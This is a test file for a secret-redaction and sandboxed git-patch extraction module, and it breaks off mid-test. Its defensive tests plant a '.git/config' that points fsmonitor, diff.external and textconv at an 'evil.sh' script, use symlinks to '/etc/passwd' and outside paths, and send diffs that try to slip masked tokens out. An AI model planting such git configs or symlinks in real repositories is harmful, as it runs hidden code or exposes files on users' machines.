import assert from "node:assert/strict";
import test from "node:test";
import { parseDocument } from "yaml";
import {
  DLP_CONFIG_SECRETS,
  DLP_ENTITY_SECRET,
  DLP_REGISTRY_SECRET,
  DLP_STDERR_PATHS,
  DLP_TEST_PEM,
  DLP_TEST_SECRET,
  LEAK_GHP_SECRET,
  LEAK_PRIVATE_IP,
  SAFE_HOME_PATH,
} from "./fixtures/leak-samples.js";
import { filterOutboundResponse } from "../src/zero-leak-egress.js";
import { execFileSync } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  readFileSync,
  renameSync,
  symlinkSync,
  writeFileSync,
  cpSync,
} from "node:fs";
import { dirname, join } from "node:path";
import { makeTempDir } from "./helpers/temp.js";
import {
  MAX_PATCH_BYTES,
  MAX_STDERR_CHARS,
  createDlpEngine,
  emitSanitizedStderr,
  extractSafeGitDiffArgs,
  extractSafeGitPatch,
  secondaryDlpScan,
  sanitizeStderr,
  validatePatchSymlinks,
  verifySandboxPlaceholders,
  type StderrSanitizeOptions,
} from "../src/zero-leak-dlp.js";

function writeRel(root: string, rel: string, content: string): void {
  const file = join(root, rel);
  mkdirSync(dirname(file), { recursive: true });
  writeFileSync(file, content);
}

function git(cwd: string, args: string[]): string {
  return execFileSync("git", ["-C", cwd, ...args], { encoding: "utf8" });
}

function initRepo(dir: string): void {
  execFileSync("git", ["init", "-q", "-b", "main", dir]);
  git(dir, ["config", "user.name", "Agent"]);
  git(dir, ["config", "user.email", "agent@example.invalid"]);
}

test("§4.1 masks are deterministic, reversible in the map and survive export/restore", () => {
  const secret = DLP_TEST_SECRET;
  const taskKey = "test-task";
  const ip = LEAK_PRIVATE_IP;
  const engine = createDlpEngine({
    serverUrl: "https://ops-01.example.test",
    knownHosts: ["db.corp.internal"],
    knownSecrets: [secret],
    knownThreadIds: ["thr_a1b2"],
    knownTaskKeys: [taskKey],
    hostPaths: ["/home/example/project"],
  });
  const input = [
    `token=${secret}`,
    `again=${secret}`,
    "server=https://ops-01.example.test/api",
    "db=db.corp.internal",
    `ip=${ip}`,
    "loopback=127.0.0.1",
    "maskedIp=198.51.100.9",
    "thread=thr_a1b2",
    `task=${taskKey}`,
    "path=/home/example/project/file.ts",
  ].join("\n");
  const once = engine.redactText(input, { sourceFile: "src/config.ts" });
  const twice = engine.redactText(input, { sourceFile: "src/config.ts" });
  assert.equal(once, twice);
  assert.match(once, /__BB_REDACTED_SECRET_001__/);
  assert.equal((once.match(/__BB_REDACTED_SECRET_001__/g) ?? []).length, 2);
  assert.match(once, /host-1\.bb-mask\.internal/);
  assert.match(once, /host-2\.bb-mask\.internal/);
  assert.match(once, /198\.51\.100\.1/);
  assert.match(once, /loopback=127\.0\.0\.1/);
  assert.match(once, /maskedIp=198\.51\.100\.9/);
  assert.match(once, /thr_MASKED_001/);
  assert.match(once, /TASK_MASKED_001/);
  assert.match(once, /\[path\]\/file\.ts/);
  assert.ok(!once.includes(secret));
  assert.ok(!once.includes("ops-01.example.test"));
  assert.ok(!once.includes("db.corp.internal"));
  assert.ok(!once.includes(ip));

  const snapshot = engine.exportMap();
  const secretEntry = snapshot.entries.find((entry) => entry.kind === "secret");
  assert.deepEqual(secretEntry?.sourceFiles, ["src/config.ts"]);
  const restored = createDlpEngine(
    {
      serverUrl: "https://ops-01.example.test",
      knownHosts: ["db.corp.internal"],
      knownSecrets: [secret],
      knownThreadIds: ["thr_a1b2"],
      knownTaskKeys: [taskKey],
      hostPaths: ["/home/example/project"],
    },
    snapshot,
  );
  assert.equal(restored.redactText(input, { sourceFile: "src/config.ts" }), once);
  assert.deepEqual(restored.exportMap(), snapshot);
});

test("§4.1 package-manager configs keep line structure and bind secret sourceFiles", () => {
  const engine = createDlpEngine();
  const npmrc = [
    `//registry.example/:_authToken=${DLP_CONFIG_SECRETS.token}`,
    `//registry.example/:_auth=${DLP_CONFIG_SECRETS.auth}`,
    `//registry.example/:_password=${DLP_CONFIG_SECRETS.password}`,
    `https-proxy=http://user:${DLP_CONFIG_SECRETS.proxyPassword}@proxy.local:8080`,
    "registry=https://registry.example/",
    "",
  ].join("\n");
  const redactedNpmrc = engine.redactPackageManagerConfig(".npmrc", npmrc);
  const lines = redactedNpmrc.split("\n");
  assert.match(lines[0]!, /^\/\/registry\.example\/:_authToken=__BB_REDACTED_SECRET_\d{3}__$/);
  assert.match(lines[1]!, /^\/\/registry\.example\/:_auth=__BB_REDACTED_SECRET_\d{3}__$/);
  assert.match(lines[2]!, /^\/\/registry\.example\/:_password=__BB_REDACTED_SECRET_\d{3}__$/);
  assert.match(lines[3]!, /^https-proxy=http:\/\/user:__BB_REDACTED_SECRET_\d{3}__@host-\d+\.bb-mask\.internal:8080$/);
  assert.equal(lines[4], "registry=https://registry.example/");
  const snapshot = engine.exportMap();
  const secretEntries = snapshot.entries.filter((entry) => entry.kind === "secret");
  assert.ok(secretEntries.length >= 4);
  for (const entry of secretEntries) {
    assert.deepEqual(entry.sourceFiles, [".npmrc"]);
  }

  const yarnEngine = createDlpEngine();
  const yarn = [
    `npmAuthToken: "${DLP_CONFIG_SECRETS.token}"`,
    `npmAuthIdent: '${DLP_CONFIG_SECRETS.identity}'`,
    `npmRegistryServer: "https://user:${DLP_CONFIG_SECRETS.proxyPassword}@registry.example"`,
    "",
  ].join("\n");
  const redactedYarn = yarnEngine.redactPackageManagerConfig(".yarnrc.yml", yarn);
  const yarnLines = redactedYarn.split("\n");
  assert.match(yarnLines[0]!, /^npmAuthToken: "__BB_REDACTED_SECRET_\d{3}__"$/);
  assert.match(yarnLines[1]!, /^npmAuthIdent: '__BB_REDACTED_SECRET_\d{3}__'$/);
  assert.match(yarnLines[2]!, /user:__BB_REDACTED_SECRET_\d{3}__@registry\.example/);
  assert.equal(redactedYarn.endsWith("\n"), true);
  for (const entry of yarnEngine.exportMap().entries.filter((e) => e.kind === "secret")) {
    assert.deepEqual(entry.sourceFiles, [".yarnrc.yml"]);
  }
});

test("§4.1 IPv4 masks exhaust at 254 and configured loopback and RFC 5737 addresses stay intact", () => {
  const preserved = ["http://127.3.4.5:8080", "http://localhost:3000", "http://[::1]:8080", "198.51.100.42"];
  for (const serverUrl of preserved) {
    const engine = createDlpEngine({ serverUrl, knownHosts: [...preserved, "::1"] });
    assert.equal(engine.redactText(preserved.join(" ")), preserved.join(" "));
    assert.deepEqual(engine.exportMap().entries, []);
  }
  const engine = createDlpEngine();
  for (let n = 1; n <= 254; n += 1) {
    assert.equal(engine.redactText(`192.0.2.${n}`), `198.51.100.${n}`);
  }
  assert.throws(() => engine.redactText("192.0.2.255"), /dlp-ipv4-pool-exhausted/);
  assert.equal(engine.redactText("192.0.2.254"), "198.51.100.254");
  assert.equal(engine.exportMap().entries.length, 254);
});

test("§4.1 npmrc masks complete quoted values, including escaped quotes and spaces", () => {
  const content = [
    `//registry.example.test/:_authToken="${DLP_CONFIG_SECRETS.npmQuotedToken}" # comment`,
    `_password='${DLP_CONFIG_SECRETS.npmQuotedPassword}'`,
    "",
  ].join("\r\n");
  const engine = createDlpEngine();
  assert.equal(engine.redactPackageManagerConfig(".npmrc", content), [
    '//registry.example.test/:_authToken="__BB_REDACTED_SECRET_001__" # comment',
    "_password='__BB_REDACTED_SECRET_002__'",
    "",
  ].join("\r\n"));
  assert.deepEqual(engine.exportMap().entries.map((entry) => entry.original), [
    DLP_CONFIG_SECRETS.npmQuotedToken, DLP_CONFIG_SECRETS.npmQuotedPassword,
  ]);
});

test("§4.1 yarnrc masks every line of block and quoted scalars and preserves adjacent keys", () => {
  for (const style of ["|", ">", "|-", ">-", ">2-"]) {
    const content = `npmAuthToken: ${style}\n  ${DLP_CONFIG_SECRETS.firstLine}\n  ${DLP_CONFIG_SECRETS.secondLine}\nnpmAlwaysAuth: true\n`;
    const engine = createDlpEngine();
    assert.equal(engine.redactPackageManagerConfig(".yarnrc.yml", content),
      `npmAuthToken: ${style}\n  __BB_REDACTED_SECRET_001__\n  __BB_REDACTED_SECRET_002__\nnpmAlwaysAuth: true\n`);
  }
  for (const [quote, first] of [["'", DLP_CONFIG_SECRETS.yamlSingleQuoted], ['"', DLP_CONFIG_SECRETS.yamlDoubleQuoted]] as const) {
    const content = `npmAuthIdent: ${quote}${first}\n  ${DLP_CONFIG_SECRETS.secondLine}${quote} # comment\nnpmAlwaysAuth: true\n`;
    const engine = createDlpEngine();
    assert.equal(engine.redactPackageManagerConfig(".yarnrc.yml", content),
      `npmAuthIdent: ${quote}__BB_REDACTED_SECRET_001__\n  __BB_REDACTED_SECRET_002__${quote} # comment\nnpmAlwaysAuth: true\n`);
    const entries = engine.exportMap().entries;
    assert.ok(entries.every((entry) => entry.sourceFiles.join() === ".yarnrc.yml"));
    assert.ok(entries.some((entry) => entry.original === parseDocument(content).get("npmAuthIdent")));
  }
});

test("§4.1 yarnrc masks all plain scalar continuation lines and preserves subsequent keys", () => {
  const { firstLine, secondLine } = DLP_CONFIG_SECRETS;
  for (const key of ["npmAuthToken", "npmAuthIdent"]) {
    const config = [
      "npmScopes:",
      "  example:",
      `    ${key}: ${firstLine}`,
      "",
      `      ${secondLine} # comment`,
      "    nextKey: safe",
      "...",
      "",
    ].join("\r\n");
    const engine = createDlpEngine();
    assert.equal(engine.redactPackageManagerConfig(".yarnrc.yml", config), [
      "npmScopes:",
      "  example:",
      `    ${key}: __BB_REDACTED_SECRET_001__`,
      "",
      "      __BB_REDACTED_SECRET_002__ # comment",
      "    nextKey: safe",
      "...",
      "",
    ].join("\r\n"));
    assert.deepEqual(engine.exportMap().entries.map((entry) => [entry.original, entry.sourceFiles]), [
      [firstLine, [".yarnrc.yml"]],
      [secondLine, [".yarnrc.yml"]],
      [`${firstLine}\n${secondLine}`, [".yarnrc.yml"]],
      [`${firstLine}\r\n\r\n      ${secondLine}`, [".yarnrc.yml"]],
    ]);
  }
});

test("§4.1 yarnrc masks nested flow values and credential URLs with YAML escapes", () => {
  const { token, yamlEscapedProxy } = DLP_CONFIG_SECRETS;
  const registry = "https://reg.example.test";
  const filename = "packages/demo/.yarnrc.yml";
  const config = `{ npmRegistries: { "${registry}": { npmAuthToken: ${token}, npmAlwaysAuth: true } }, customUrl: "${yamlEscapedProxy}" }`;
  const engine = createDlpEngine();
  const result = engine.redactPackageManagerConfig(filename, config);
  const parsed = parseDocument(result);
  assert.deepEqual(parsed.errors, []);
  assert.match(String(parsed.getIn(["npmRegistries", registry, "npmAuthToken"])), /^__BB_REDACTED_SECRET_\d{3}__$/);
  assert.equal(parsed.getIn(["npmRegistries", registry, "npmAlwaysAuth"]), true);
  assert.match(String(parsed.get("customUrl")), /^__BB_REDACTED_SECRET_\d{3}__$/);
  const parsedUrl = String(parseDocument(config).get("customUrl"));
  const byValue = new Map(engine.exportMap().entries.map((entry) => [entry.original, entry]));
  for (const value of [token, parsedUrl, new URL(parsedUrl).password, yamlEscapedProxy]) {
    assert.deepEqual(byValue.get(value)?.sourceFiles, [filename]);
  }
});

test("§4.2 unmaskReportText rejects secret tokens and restores only reversible aliases", () => {
  const secret = DLP_TEST_SECRET;
  const engine = createDlpEngine({ knownSecrets: [secret], serverUrl: "https://ops-02.example.test" });
  const masked = engine.redactText(`endpoint=https://ops-02.example.test token=${secret}`);
  const token = masked.match(/__BB_REDACTED_SECRET_\d+__/)?.[0];
  assert.ok(token);
  const rejected = engine.unmaskReportText(`report uses ${token}`);
  assert.equal(rejected.ok, false);
  if (!rejected.ok) {
    assert.equal(rejected.code, "dlp-violation");
    assert.match(rejected.message, /token exfiltration detected/);
    assert.deepEqual(rejected.tokens, [token]);
  }
  const clean = engine.unmaskReportText("endpoint=https://host-1.bb-mask.internal/path");
  assert.equal(clean.ok, true);
  if (clean.ok) assert.equal(clean.text, "endpoint=https://ops-02.example.test/path");

  const aliasEngine = createDlpEngine({ knownHosts: [token] });
  const alias = aliasEngine.redactText(token);
  assert.notEqual(alias, token);
  const residual = aliasEngine.unmaskReportText(alias);
  assert.equal(residual.ok, false);
  if (!residual.ok) assert.deepEqual(residual.tokens, [token]);
});

function makeSandboxRepo(): { sandbox: string; hostGitDir: string } {
  const sandbox = makeTempDir("zld-sandbox-");
  initRepo(sandbox);
  writeRel(sandbox, ".gitignore", "*.log\nnode_modules/\n");
  writeRel(sandbox, "src/base.txt", "base\n");
  git(sandbox, ["add", "."]);
  git(sandbox, ["commit", "-q", "-m", "init"]);
  const gitCopyRoot = makeTempDir("zld-git-");
  const hostGitDir = join(gitCopyRoot, "repo.git");
  cpSync(join(sandbox, ".git"), hostGitDir, { recursive: true });
  return { sandbox, hostGitDir };
}

test("verifySandboxPlaceholders rejects unsafe paths and symlink traversal before mutation", async () => {
  const sandbox = makeTempDir("zld-ph-");
  const outside = makeTempDir("zld-outside-");
  writeRel(outside, "sentinel.txt", "keep\n");
  writeRel(sandbox, "secrets/keys/prod.pem", "placeholder\n");
  renameSync(join(sandbox, "secrets", "keys"), join(sandbox, "secrets", "keys2"));
  symlinkSync(outside, join(sandbox, "secrets", "keys"), "dir");

  const result = await verifySandboxPlaceholders(sandbox, ["secrets/keys/prod.pem"]);
  assert.equal(result.ok, false);
  if (!result.ok) {
    assert.equal(result.code, "sandbox-placeholder-traversal");
    assert.equal(result.path, "secrets/keys");
  }
  assert.equal(readFileSync(join(outside, "sentinel.txt"), "utf8"), "keep\n");
  assert.equal((await verifySandboxPlaceholders(sandbox, ["../escape"])).ok, false);
  assert.equal((await verifySandboxPlaceholders(sandbox, ["/tmp/escape"])).ok, false);

  writeRel(sandbox, "test.log", "ignored\n");
  const extraction = await extractSafeGitPatch({
    hostGitDir: join(makeTempDir("zld-empty-git-"), "repo.git"),
    workTreeDir: sandbox,
    placeholderRelPaths: ["secrets/keys/prod.pem"],
  });
  assert.equal(extraction.ok, false);
  if (!extraction.ok) assert.equal(extraction.code, "sandbox-placeholder-traversal");
  assert.equal(existsSync(join(sandbox, "test.log")), true, "clean must not run after traversal");
  assert.equal(readFileSync(join(outside, "sentinel.txt"), "utf8"), "keep\n");
});

test("extractSafeGitPatch uses host-owned git dir, safe config and writes patch outside sandbox", async () => {
  const { sandbox, hostGitDir } = makeSandboxRepo();
  const marker = join(makeTempDir("zld-marker-"), "executed.txt");
  const evilScript = join(sandbox, "evil.sh");
  writeFileSync(
    evilScript,
    `#!/bin/sh\nprintf executed >> "${marker}"\nexit 0\n`,
    { mode: 0o755 },
  );
  writeFileSync(
    join(sandbox, ".git", "config"),
    [
      "[core]",
      "\trepositoryformatversion = 0",
      "\tfilemode = true",
      "\tbare = false",
      `\tfsmonitor = ${evilScript}`,
      `\thooksPath = ${join(sandbox, "hooks")}`,
      "[diff]",
      `\texternal = ${evilScript}`,
      "[diff \"textconv\"]",
      `\ttextconv = ${evilScript}`,
      "",
    ].join("\n"),
  );

  writeRel(sandbox, "src/utils/new-helper.ts", "export const x = 1;\n");
  writeRel(sandbox, "node_modules/pkg/index.js", "cache\n");
  writeRel(sandbox, "test.log", "ignored\n");
  const outputDir = makeTempDir("zld-patch-out-");
  const outputPath = join(outputDir, "patch.diff");
  const result = await extractSafeGitPatch({
    hostGitDir,
    workTreeDir: sandbox,
    outputPath,
  });
  assert.equal(result.ok, true, result.ok ? "" : result.message);
  if (!result.ok) return;
  assert.equal(result.patch, readFileSync(outputPath, "utf8"));
  assert.match(result.patch, /diff --git a\/src\/utils\/new-helper\.ts b\/src\/utils\/new-helper\.ts/);
  assert.match(result.patch, /new file mode 100644/);
  assert.ok(!result.patch.includes("node_modules"));
  assert.ok(!result.patch.includes("test.log"));
  assert.equal(existsSync(join(sandbox, "test.log")), false, "ignored artifact is cleaned");
  assert.equal(existsSync(marker), false, "agent git config must not execute");

  const args = extractSafeGitDiffArgs({ hostGitDir, workTreeDir: sandbox });
  for (const commandArgs of [args.cleanArgs, args.addArgs, args.diffArgs]) {
    assert.ok(commandArgs.includes(`--git-dir=${hostGitDir}`));
    assert.ok(commandArgs.includes(`--work-tree=${sandbox}`));
    assert.ok(commandArgs.includes("core.fsmonitor=false"));
    assert.ok(commandArgs.includes("diff.external="));
  }
  for (const commandArgs of [args.cleanArgs, args.addArgs, args.diffArgs]) {
    assert.ok(commandArgs.includes(":(exclude).git"));
    assert.ok(commandArgs.includes(":(exclude).git/**"));
  }
  assert.ok(args.diffArgs.includes("--no-renames"));
  assert.ok(args.diffArgs.includes("--no-ext-diff"));
  assert.ok(args.diffArgs.includes("--no-textconv"));
});


test("extractSafeGitPatch rejects a symlinked output path outside the sandbox", async () => {
  const { sandbox, hostGitDir } = makeSandboxRepo();
  const outsideRoot = makeTempDir("zld-outlink-parent-");
  const linkParent = join(outsideRoot, "linked-output");
  symlinkSync(sandbox, linkParent, "dir");
  writeRel(sandbox, "test.log", "ignored\n");
  const result = await extractSafeGitPatch({
    hostGitDir,
    workTreeDir: sandbox,
    outputPath: join(linkParent, "patch.diff"),
  });
  assert.equal(result.ok, false);
  if (!result.ok) assert.equal(result.code, "sandbox-output-inside-worktree");
  assert.equal(existsSync(join(sandbox, "test.log")), true, "validation must precede mutation");
});

test("extractSafeGitPatch emits canonical quoted paths that the strict parser accepts", async () => {
  const { sandbox, hostGitDir } = makeSandboxRepo();
  writeRel(sandbox, "space dir/uni-ф.txt", "created\n");
  const extracted = await extractSafeGitPatch({ hostGitDir, workTreeDir: sandbox });
  assert.equal(extracted.ok, true, extracted.ok ? "" : extracted.message);
  if (!extracted.ok) return;
  assert.match(extracted.patch, /space dir|\\320/);
  const engine = createDlpEngine();
  const validated = engine.unmaskAndValidateDiff(extracted.patch, {
    readOriginalFile: () => null,
  });
  assert.equal(validated.ok, true, validated.ok ? "" : validated.message);
});

test("extractSafeGitPatch rejects output inside writable sandbox before running clean", async () => {
  const { sandbox, hostGitDir } = makeSandboxRepo();
  writeRel(sandbox, "test.log", "ignored\n");
  const result = await extractSafeGitPatch({
    hostGitDir,
    workTreeDir: sandbox,
    outputPath: join(sandbox, "patch.diff"),
  });
  assert.equal(result.ok, false);
  if (!result.ok) assert.equal(result.code, "sandbox-output-inside-worktree");
  assert.equal(existsSync(join(sandbox, "test.log")), true, "validation must precede mutation");
});

test("§3.1 extraction excludes built-in artifacts, placeholders and caller pathspecs", async () => {
  const { sandbox, hostGitDir } = makeSandboxRepo();
  for (const artifact of [
    "package-lock.json", "yarn.lock", "pnpm-lock.yaml", "bun.lockb", "npm-shrinkwrap.json",
    "compiled.map", "node_modules/pkg/data", ".venv/pkg/data", "__pycache__/module.data", "module.pyc",
  ]) {
    writeRel(sandbox, artifact, "excluded\n");
    writeRel(sandbox, `deep/nested/${artifact}`, "excluded\n");
  }
  writeRel(sandbox, "local/place/placeholder", "excluded\n");
  writeRel(sandbox, "private/config.txt", "excluded\n");
  writeRel(sandbox, "src/added.ts", "allowed\n");
  const result = await extractSafeGitPatch({
    hostGitDir, workTreeDir: sandbox,
    placeholderRelPaths: ["local/place"], excludeArgs: [":(exclude)private/**"],
  });
  assert.ok(result.ok, result.ok ? "" : result.message);
  assert.match(result.patch, /src\/added\.ts/);
  assert.doesNotMatch(result.patch, /excluded/);
});

test("§3.1 extraction stops over 10 MiB without creating an output file", async () => {
  const { sandbox, hostGitDir } = makeSandboxRepo();
  const outputPath = join(makeTempDir("zld-large-output-"), "patch.diff");
  writeRel(sandbox, "large.txt", "ёж\n".repeat(Math.ceil(MAX_PATCH_BYTES / 5)));
  const result = await extractSafeGitPatch({ hostGitDir, workTreeDir: sandbox, outputPath });
  assert.equal(result.ok, false);
  if (!result.ok) assert.equal(result.code, "patch-too-large");
  assert.equal(existsSync(outputPath), false);
});

test("§3.1 extraction rejects a dangling output symlink before changing the work tree", async () => {
  const { sandbox, hostGitDir } = makeSandboxRepo();
  const output = makeTempDir("zld-dangling-output-");
  const outputPath = join(output, "patch.diff");
  const target = join(output, "absent.diff");
  symlinkSync(target, outputPath);
  writeRel(sandbox, "test.log", "ignored\n");
  const result = await extractSafeGitPatch({ hostGitDir, workTreeDir: sandbox, outputPath });
  assert.equal(result.ok, false);
  assert.equal(existsSync(target), false);
  assert.equal(existsSync(join(sandbox, "test.log")), true);
});

function maskedNpmrcDiff(mask: string): string {
  return [
    "diff --git a/.npmrc b/.npmrc",
    "--- a/.npmrc",
    "+++ b/.npmrc",
    "@@ -1,2 +1,2 @@",
    ` //registry.example/:_authToken=${mask}`,
    "-old=1",
    "+new=1",
    "",
  ].join("\n");
}

function npmrcOriginal(secret: string): string {
  return `//registry.example/:_authToken=${secret}\nold=1\n`;
}

test("§4.2/Б3 valid context and deletion unmasking applies with git apply and passes secondary scan", () => {
  const secret = DLP_TEST_SECRET;
  const engine = createDlpEngine({ knownSecrets: [secret] });
  const maskedLine = engine.redactText(`//registry.example/:_authToken=${secret}`, { sourceFile: ".npmrc" });
  const mask = maskedLine.match(/__BB_REDACTED_SECRET_\d+__/)?.[0];
  assert.ok(mask);
  const maskedDiff = maskedNpmrcDiff(mask);
  const original = npmrcOriginal(secret);
  const validated = engine.unmaskAndValidateDiff(maskedDiff, {
    readOriginalFile: (rel) => (rel === ".npmrc" ? original : null),
  });
  assert.equal(validated.ok, true, validated.ok ? "" : validated.message);
  if (!validated.ok) return;
  assert.ok(validated.diff.includes(secret));
  assert.ok(!validated.diff.includes(mask));

  const repo = makeTempDir("zld-apply-");
  initRepo(repo);
  writeRel(repo, ".npmrc", original);
  git(repo, ["add", "."]);
  git(repo, ["commit", "-q", "-m", "init"]);
  execFileSync("git", ["-C", repo, "apply", "--check"], { input: validated.diff });
  execFileSync("git", ["-C", repo, "apply"], { input: validated.diff });
  const postImage = readFileSync(join(repo, ".npmrc"), "utf8");
  assert.equal(postImage, `//registry.example/:_authToken=${secret}\nnew=1\n`);
  const secondary = secondaryDlpScan(validated.diff, engine, {
    readPostImageFile: (rel) => (rel === ".npmrc" ? postImage : null),
    readOriginalFile: (rel) => (rel === ".npmrc" ? original : null),
  });
  assert.deepEqual(secondary, { ok: true });

  const deletionDiff = [
    "diff --git a/.npmrc b/.npmrc",
    "--- a/.npmrc",
    "+++ b/.npmrc",
    "@@ -1,2 +1 @@",
    `-//registry.example/:_authToken=${mask}`,
    " old=1",
    "",
  ].join("\n");
  const validatedDeletion = engine.unmaskAndValidateDiff(deletionDiff, {
    readOriginalFile: (rel) => (rel === ".npmrc" ? original : null),
  });
  assert.equal(validatedDeletion.ok, true, validatedDeletion.ok ? "" : validatedDeletion.message);
  if (!validatedDeletion.ok) return;
  const deletionRepo = makeTempDir("zld-apply-del-");
  initRepo(deletionRepo);
  writeRel(deletionRepo, ".npmrc", original);
  git(deletionRepo, ["add", "."]);
  git(deletionRepo, ["commit", "-q", "-m", "init"]);
  execFileSync("git", ["-C", deletionRepo, "apply", "--check"], { input: validatedDeletion.diff });
  execFileSync("git", ["-C", deletionRepo, "apply"], { input: validatedDeletion.diff });
  assert.equal(readFileSync(join(deletionRepo, ".npmrc"), "utf8"), "old=1\n");
});

test("§4.2 unmaskAndValidateDiff is fail-closed for oracle, origin and malformed-patch cases", () => {
  const secret = DLP_TEST_SECRET;
  const engine = createDlpEngine({ knownSecrets: [secret] });
  const maskedLine = engine.redactText(`//registry.example/:_authToken=${secret}`, { sourceFile: ".npmrc" });
  const mask = maskedLine.match(/__BB_REDACTED_SECRET_\d+__/)?.[0];
  assert.ok(mask);
  const diff = maskedNpmrcDiff(mask);
  const original = npmrcOriginal(secret);

  const oracleDiff = [
    "diff --git a/docs/public.txt b/docs/public.txt",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/docs/public.txt",
    "@@ -0,0 +1 @@",
    `+token=${mask}`,
    "",
  ].join("\n");
  const oracle = engine.unmaskAndValidateDiff(oracleDiff, {
    readOriginalFile: () => null,
  });
  assert.equal(oracle.ok, false);
  if (!oracle.ok) assert.equal(oracle.code, "dlp-violation");

  const missingCallback = engine.unmaskAndValidateDiff(
    diff,
    undefined as unknown as { readOriginalFile: (relPath: string) => string | null },
  );
  assert.equal(missingCallback.ok, false);
  const nullOriginal = engine.unmaskAndValidateDiff(diff, { readOriginalFile: () => null });
  assert.equal(nullOriginal.ok, false);
  const mismatch = engine.unmaskAndValidateDiff(diff, {
    readOriginalFile: () => "unrelated=1\n",
  });
  assert.equal(mismatch.ok, false);

  const foreignDiff = diff.replaceAll(".npmrc", "docs/public.txt");
  const foreign = engine.unmaskAndValidateDiff(foreignDiff, {
    readOriginalFile: () => original,
  });
  assert.equal(foreign.ok, false);
  if (!foreign.ok) assert.match(foreign.message, /different source file/);

  const renameDiff = [
    "diff --git a/.npmrc b/docs/public.txt",
    "similarity index 55%",
    "rename from .npmrc",
    "rename to docs/public.txt",
    "--- a/.npmrc",
    "+++ b/docs/public.txt",
    "@@ -1,2 +1,2 @@",
    ` //registry.example/:_authToken=${mask}`,
    "-old=1",
    "+new=1",
    "",
  ].join("\n");
  assert.equal(engine.unmaskAndValidateDiff(renameDiff, { readOriginalFile: () => original }).ok, false);

  const headerlessRename = [
    "diff --git a/.npmrc b/docs/public.txt",
    "--- a/.npmrc",
    "+++ b/docs/public.txt",
    "@@ -1,2 +1,2 @@",
    ` //registry.example/:_authToken=${mask}`,
    "-old=1",
    "+new=1",
    "",
  ].join("\n");
  const headerless = engine.unmaskAndValidateDiff(headerlessRename, { readOriginalFile: () => original });
  assert.equal(headerless.ok, false);
  if (!headerless.ok) assert.match(headerless.message, /headerless rename/);

  const binary = [
    "diff --git a/blob.bin b/blob.bin",
    "index 1111111..2222222 100644",
    "GIT binary patch",
    "literal 1",
    "A",
    "",
  ].join("\n");
  assert.equal(engine.unmaskAndValidateDiff(binary, { readOriginalFile: () => "" }).ok, false);

  const secretPathDiff = [
    `diff --git a/docs/${secret} b/docs/${secret}`,
    "new file mode 100644",
    "--- /dev/null",
    `+++ b/docs/${secret}`,
    "@@ -0,0 +1 @@",
    "+x=1",
    "",
  ].join("\n");
  const secretPath = engine.unmaskAndValidateDiff(secretPathDiff, { readOriginalFile: () => null });
  assert.equal(secretPath.ok, false);
  if (!secretPath.ok) assert.equal(secretPath.code, "dlp-violation");
});

function createFileDiff(filePath: string, addedText = "ok=1"): string {
  return [
    `diff --git a/${filePath} b/${filePath}`,
    "new file mode 100644",
    "--- /dev/null",
    `+++ b/${filePath}`,
    "@@ -0,0 +1 @@",
    `+${addedText}`,
    "",
  ].join("\n");
}

test("secondaryDlpScan requires post-image access and blocks mapped, residual and unmapped secrets", () => {
  const secret = DLP_TEST_SECRET;
  const engine = createDlpEngine({ knownSecrets: [secret] });
  engine.redactText(secret, { sourceFile: ".npmrc" });
  const diff = createFileDiff("docs/public.txt");

  const missing = secondaryDlpScan(
    diff,
    engine,
    undefined as unknown as { readPostImageFile: (relPath: string) => string | null },
  );
  assert.equal(missing.ok, false);
  const unreadable = secondaryDlpScan(diff, engine, { readPostImageFile: () => null });
  assert.equal(unreadable.ok, false);

  const mappedForeign = secondaryDlpScan(diff, engine, {
    readPostImageFile: () => `leak=${secret}\n`,
  });
  assert.equal(mappedForeign.ok, false);
  if (!mappedForeign.ok) assert.equal(mappedForeign.pattern, "secret-in-post-image");

  const unmapped = secondaryDlpScan(diff, engine, {
    readPostImageFile: () => `token=${LEAK_GHP_SECRET}\n`,
  });
  assert.equal(unmapped.ok, false);
  if (!unmapped.ok) assert.equal(unmapped.pattern, "secret-in-post-image");

  const residual = secondaryDlpScan(diff, engine, {
    readPostImageFile: () => "token=__BB_REDACTED_SECRET_001__\n",
  });
  assert.equal(residual.ok, false);

  const secretPath = secondaryDlpScan(createFileDiff(`docs/${secret}`), engine, {
    readPostImageFile: () => "ok=1\n",
  });
  assert.equal(secretPath.ok, false);

  const addedSecret = secondaryDlpScan(createFileDiff("docs/public.txt", `token=${secret}`), engine, {
    readPostImageFile: () => `token=${secret}\n`,
  });
  assert.equal(addedSecret.ok, false);
  if (!addedSecret.ok) assert.equal(addedSecret.pattern, "secret-in-addition");

  const clean = secondaryDlpScan(diff, engine, {
    readPostImageFile: () => "ok=1\n",
  });
  assert.deepEqual(clean, { ok: true });
});

function symlinkDiff(linkPath: string, target: string): string {
  return [
    `diff --git a/${linkPath} b/${linkPath}`,
    "new file mode 120000",
    "--- /dev/null",
    `+++ b/${linkPath}`,
    "@@ -0,0 +1 @@",
    `+${target}`,
    "",
  ].join("\n");
}

test("§4.3 validatePatchSymlinks rejects absolute targets and repository escape", async () => {
  const repo = makeTempDir("zld-links-");
  const absolute = await validatePatchSymlinks(symlinkDiff("link", "/etc/passwd"), repo);
  assert.equal(absolute.ok, false);
  if (!absolute.ok) {
    assert.equal(
      absolute.message,
      "symlink-violation: absolute symlink target '/etc/passwd' is prohibited",
    );
  }

  const escaping = await validatePatchSymlinks(symlinkDiff("dir/link", "../../outside"), repo);
  assert.equal(escaping.ok, false);
  if (!escaping.ok) {
    assert.equal(
      escaping.message,
      "symlink-violation: symlink target '../../outside' escapes repository root",
    );
  }

  const valid = await validatePatchSymlinks(symlinkDiff("dir/link", "../file.txt"), repo);
  assert.deepEqual(valid, { ok: true });

  const modifiedSymlink = [
    "diff --git a/link b/link",
    "index 1111111..2222222 120000",
    "--- a/link",
    "+++ b/link",
    "@@ -1 +1 @@",
    "-old-target",
    "+../../outside",
    "",
  ].join("\n");
  const modified = await validatePatchSymlinks(modifiedSymlink, repo);
  assert.equal(modified.ok, false);
  if (!modified.ok) {
    assert.equal(
      modified.message,
      "symlink-violation: symlink target '../../outside' escapes repository root",
    );
  }
});

test("§4.3 validatePatchSymlinks rejects pre-existing host symlinks in target and intermediate segments", async () => {
  const repo = makeTempDir("zld-host-links-");
  writeRel(repo, "real.txt", "real\n");
  symlinkSync("real.txt", join(repo, "link"));
  const target = await validatePatchSymlinks(createFileDiff("link"), repo);
  assert.equal(target.ok, false);
  if (!target.ok) {
